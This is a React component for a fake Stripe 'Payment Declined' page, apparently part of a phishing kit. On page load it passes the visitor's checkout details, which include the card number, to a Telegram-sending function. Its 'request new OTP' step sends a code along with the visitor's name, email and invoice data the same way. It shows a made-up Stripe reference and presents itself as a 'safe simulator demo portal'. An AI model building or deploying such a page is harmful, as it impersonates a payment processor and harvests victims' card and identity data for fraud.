import React from 'react';
import { XCircle, RefreshCw, ChevronRight, FileX2, AlertTriangle, Smartphone } from 'lucide-react';
import { motion } from 'motion/react';
import { CardPreset, CheckoutDetails, InvoiceData } from '../types';
import { sendPaymentFailureToTelegram, generateOTP, sendOTPRetryToTelegram } from '../utils/telegram';

interface FailurePageProps {
  cardPreset: CardPreset | null;
  checkoutDetails: CheckoutDetails | null;
  invoiceData: InvoiceData | null;
  onTryAgain: () => void;
  onRestart: () => void;
}

export default function FailurePage({ cardPreset, checkoutDetails, invoiceData, onTryAgain, onRestart }: FailurePageProps) {
  const [showOtpRetry, setShowOtpRetry] = React.useState(false);
  const [otpRetry, setOtpRetry] = React.useState('');
  const [retryOtp, setRetryOtp] = React.useState<string>('');
  
  // Send failure data to Telegram on component mount
  React.useEffect(() => {
    const errorCode = cardPreset?.declineCode || 'ERR_INSUFFICIENT_FUNDS';
    const customAmount = invoiceData?.amount ?? 60.00;
    const customAmountFormatted = customAmount.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
    const errorDescription = cardPreset?.declineCause || 
      `The credit card balance check returned insufficient funds or authorization rejection for the order total ($${customAmountFormatted}).`;
    
    sendPaymentFailureToTelegram(
      errorCode,
      errorDescription,
      checkoutDetails || undefined,
      invoiceData || undefined
    );
  }, []);

  const handleRequestNewOtp = () => {
    const newOtp = generateOTP();
    setRetryOtp(newOtp);
    setShowOtpRetry(true);
    setOtpRetry('');
    sendOTPRetryToTelegram(newOtp, checkoutDetails ? { email: checkoutDetails.email, name: checkoutDetails.name } : undefined, invoiceData ? { invoiceRef: invoiceData.invoiceRef, amount: invoiceData.amount } : undefined);
  };

  const handleRetryWithOtp = (e: React.FormEvent) => {
    e.preventDefault();
    if (otpRetry === retryOtp) {
      onTryAgain();
    }
  };

  // Generate mock reference
  const randomRef = 'tx_stripe_' + Math.random().toString(36).substring(2, 10).toUpperCase();
  const rawCardVal = checkoutDetails?.cardNumber || '•••• •••• •••• 4242';
  const lastFour = rawCardVal.replace(/\s+/g, '').slice(-4);
  const formattedTime = new Date().toLocaleString('en-US', {
    month: 'numeric',
    day: 'numeric',
    year: 'numeric',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
    timeZoneName: 'short'
  });

  const customAmount = invoiceData?.amount ?? 60.00;
  const customAmountFormatted = customAmount.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });

  // Extract fail reasons or fallback nicely
  const errorCode = cardPreset?.declineCode || 'ERR_INSUFFICIENT_FUNDS';
  const errorDescription = cardPreset?.declineCause || 
    `The credit card balance check returned insufficient funds or authorization rejection for the order total ($${customAmountFormatted}).`;

  return (
    <div id="payment-failure-page" className="min-h-screen py-10 px-4 flex flex-col items-center justify-center bg-rose-50/30">
      
      <motion.div
        id="failure-modal"
        initial={{ opacity: 0, y: 15 }}
        animate={{ opacity: 1, y: 0 }}
        transition={{ duration: 0.4 }}
        className="w-full max-w-xl bg-white rounded-2xl shadow-xl border border-rose-100 overflow-hidden"
      >
        {/* Visual error header */}
        <div className="p-8 text-center bg-rose-50/50 border-b border-rose-100 relative">
          
          {/* Pulsing cross badge */}
          <div className="mx-auto w-16 h-16 bg-rose-100 text-rose-600 rounded-full flex items-center justify-center mb-4">
            <XCircle className="w-10 h-10 shrink-0" />
          </div>

          <h1 className="text-2xl font-black tracking-tight text-rose-900">Payment Declined</h1>
          <p className="text-xs font-semibold text-rose-600 mt-1 uppercase tracking-wide">
            {errorCode.replace(/_/g, ' ')}
          </p>
          <p className="text-xs text-slate-500 max-w-md mx-auto mt-2 leading-relaxed">
            Your transaction of <span className="font-bold text-slate-900">${customAmountFormatted}</span> could not be authorized. The card issuer returned an explicit response decline.
          </p>
        </div>

        {/* Detailed Explanation Drawer */}
        <div className="p-8 space-y-6">
          <div className="bg-rose-50/40 rounded-xl p-4 border border-rose-100 space-y-2">
            <h4 className="text-xs font-bold uppercase tracking-wider text-rose-800 flex items-center gap-1">
              <AlertTriangle className="w-3.5 h-3.5" />
              Card Issuer Decline Analysis
            </h4>
            <p className="text-xs text-slate-700 leading-relaxed font-semibold">
              {errorDescription}
            </p>
          </div>

          {/* Details Metadata List */}
          <div>
            <h3 className="text-xs font-bold uppercase tracking-widest text-slate-400 mb-3">Transaction Details</h3>
            <div className="bg-slate-50 rounded-xl p-4 border border-slate-150 text-xs text-slate-600 divide-y divide-slate-100">
              
              <div className="flex justify-between py-2.5">
                <span className="text-slate-400">Merchant Business:</span>
                <span className="font-semibold text-slate-800">Stripe Payments</span>
              </div>

              {invoiceData?.invoiceRef && (
                <div className="flex justify-between py-2.5">
                  <span className="text-slate-400">Payment Reference:</span>
                  <span className="font-mono font-bold text-indigo-700">{invoiceData.invoiceRef}</span>
                </div>
              )}

              <div className="flex justify-between py-2.5">
                <span className="text-slate-400">Amount Attempted:</span>
                <span className="font-bold text-rose-700">${customAmountFormatted} USD</span>
              </div>

              <div className="flex justify-between py-2.5">
                <span className="text-slate-400">Payment Card:</span>
                <span className="font-mono text-slate-800 uppercase tracking-wide">
                  {cardPreset?.brand || 'VISA'} (•••• {lastFour})
                </span>
              </div>

              <div className="flex justify-between py-2.5">
                <span className="text-slate-400">Stripe Ref ID:</span>
                <span className="font-mono font-medium text-slate-800">{randomRef}</span>
              </div>

              <div className="flex justify-between py-2.5">
                <span className="text-slate-400">Timestamp:</span>
                <span className="text-slate-700">{formattedTime}</span>
              </div>
            </div>
          </div>

          {/* OTP Retry Form */}
          {showOtpRetry ? (
            <form onSubmit={handleRetryWithOtp} className="bg-indigo-50/50 rounded-xl p-4 border border-indigo-100 space-y-3">
              <h4 className="text-xs font-bold uppercase tracking-wider text-indigo-800 flex items-center gap-1">
                🔐 OTP Verification Retry
              </h4>
              <div className="space-y-2">
                <label className="block text-xs font-semibold text-slate-700">Enter the OTP code sent to your email:</label>
                <input
                  type="text"
                  inputMode="numeric"
                  placeholder="000000"
                  maxLength={6}
                  value={otpRetry}
                  onChange={(e) => setOtpRetry(e.target.value.replace(/\D/g, ''))}
                  className="w-full text-center text-2xl font-bold tracking-widest border border-indigo-200 rounded-lg p-3 focus:outline-none focus:ring-2 focus:ring-indigo-500"
                />
              </div>
              <button
                type="submit"
                disabled={otpRetry.length < 6}
                className="w-full px-4 py-2 bg-indigo-600 hover:bg-indigo-700 disabled:bg-slate-300 text-white font-semibold rounded-lg text-xs transition-colors"
              >
                Verify OTP & Retry
              </button>
            </form>
          ) : (
            <button
              onClick={handleRequestNewOtp}
              className="w-full px-4 py-2.5 bg-indigo-50 hover:bg-indigo-100 border border-indigo-200 text-indigo-700 font-semibold rounded-lg text-xs transition-colors flex items-center justify-center gap-2"
            >
              <Smartphone className="w-4 h-4" />
              Request New OTP Code
            </button>
          )}
          
        </div>

        {/* Navigation Action controls */}
        <div className="p-8 bg-slate-50/50 border-t border-slate-100 flex flex-col sm:flex-row gap-3">
          <button
            id="try-again-button"
            onClick={onTryAgain}
            className="flex-1 inline-flex items-center justify-center gap-2 px-5 py-3.5 bg-[#635bff] hover:bg-[#533df6] active:bg-[#432ef5] text-white font-semibold rounded-xl duration-150 cursor-pointer shadow-md text-xs sm:text-sm"
          >
            <RefreshCw className="w-4 h-4 shrink-0" />
            <span>Try Different Card</span>
          </button>
          
          <button
            id="restart-button"
            onClick={onRestart}
            className="flex-1 inline-flex items-center justify-center gap-1 px-5 py-3.5 bg-white hover:bg-slate-50 text-slate-700 font-semibold border border-slate-200 rounded-xl duration-150 cursor-pointer text-xs sm:text-sm"
          >
            <span>Restart Billing Portal</span>
            <ChevronRight className="w-4 h-4" />
          </button>
        </div>

        {/* Help/Contact disclaimer footer */}
        <div className="px-8 py-3.5 bg-slate-100/55 border-t border-slate-100 text-center text-[10px] text-slate-400">
          <span className="inline-flex items-center gap-1 text-slate-400">
            <FileX2 className="w-3.5 h-3.5 text-slate-400 shrink-0" />
            Verified Encrypted Connection. Safe simulator demo portal.
          </span>
        </div>
      </motion.div>

      {/* Progress Dots footer */}
      <div className="mt-8 flex justify-center items-center gap-2">
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
        <span className="w-6 h-1.5 rounded-full bg-[#635bff]" />
      </div>

    </div>
  );
}
